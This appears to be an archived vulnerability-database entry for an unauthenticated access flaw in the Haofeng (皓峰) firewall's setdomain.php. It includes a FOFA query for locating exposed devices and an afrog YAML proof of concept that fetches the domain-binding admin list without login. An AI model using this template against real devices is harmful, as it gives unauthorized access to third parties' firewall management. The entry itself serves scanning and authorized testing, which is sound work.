---
title: 'haofeng-firewall-setdomain-unauth: 皓峰防火墙 setdomain.php 越权访问漏洞'
cve: ''
severity: 中危
type: ''
vendor: ''
product: 皓峰防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/haofeng-firewall-setdomain-unauth.yaml
biupoc_url: https://poc.biu.life/ti/XASwwN7k4gExzKD4VJV5frruhMC0JZChbA68TLVE2f63LpJVHBh9hFGg7A7G-DrZk_Pr1kIhzcZnCx1gqqc-IHmpx_OtqMDHQAbPMh-2QmUAmxPloF_5rC6bbGN6bBHA34qcBMaR3A
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%9A%93%E5%B3%B0%E9%98%B2%E7%81%AB%E5%A2%99-setdomain.php-%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1517.html
- https://qkl.seebug.org/vuldb/ssvid-92130
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- http://update1.hillstonenet.com/support/IPS_Help/en/HTTP/339352.html
- https://www.ddosi.org/afrog/
- https://mrwq.github.io/vulnerability-wiki/
---

# haofeng-firewall-setdomain-unauth: 皓峰防火墙 setdomain.php 越权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XASwwN7k4gExzKD4VJV5frruhMC0JZChbA68TLVE2f63LpJVHBh9hFGg7A7G-DrZk_Pr1kIhzcZnCx1gqqc-IHmpx_OtqMDHQAbPMh-2QmUAmxPloF_5rC6bbGN6bBHA34qcBMaR3A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：皓峰防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="皓峰防火墙系统登录"

## PoC

```yaml
id: haofeng-firewall-setdomain-unauth

info:
  name: 皓峰防火墙 setdomain.php 越权访问漏洞
  author: 你是猪
  severity: medium
  description: |-
    fofa: app="皓峰防火墙系统登录"
  tags: haofeng,unauth
  created: 2023/09/02

rules:
  r0:
    request:
      method: GET
      path: /setdomain.php?action=list
    expression: response.status == 200 && response.body.bcontains(b'<title>皓峰系统管理平台</title>') && response.body.bcontains(b'域名绑定列表')  && response.body.bcontains(b'[修改]') && response.body.bcontains(b'[删除]')
expression: r0()
```

独立文件：[`pocs/2025/2025_haofeng-firewall-setdomain-unauth-皓峰防火墙-setdomain-php-越权访问漏洞.yaml`](../../pocs/2025/2025_haofeng-firewall-setdomain-unauth-皓峰防火墙-setdomain-php-越权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/haofeng-firewall-setdomain-unauth.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%9A%93%E5%B3%B0%E9%98%B2%E7%81%AB%E5%A2%99-setdomain.php-%E8%B6%8A%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1517.html
- https://qkl.seebug.org/vuldb/ssvid-92130
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- http://update1.hillstonenet.com/support/IPS_Help/en/HTTP/339352.html
- https://www.ddosi.org/afrog/
- https://mrwq.github.io/vulnerability-wiki/
